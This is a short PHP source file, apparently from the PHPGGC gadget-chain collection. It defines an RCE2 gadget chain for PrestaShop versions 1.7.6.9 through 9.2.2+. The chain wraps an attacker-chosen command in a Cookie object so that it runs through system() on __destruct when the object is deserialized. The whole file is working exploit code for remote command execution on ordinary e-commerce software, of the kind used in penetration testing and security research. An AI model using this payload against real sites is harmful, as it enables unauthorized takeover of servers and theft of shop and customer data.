<?php

namespace GadgetChain\PrestaShop;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.7.6.9 <= 9.2.2+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Core classes only. The command runs through system(), followed by a comment.
    Cookie::write() returns early when the headers are already sent.';

    public function generate(array $parameters)
    {
        return new \Cookie($parameters['command']);
    }
}
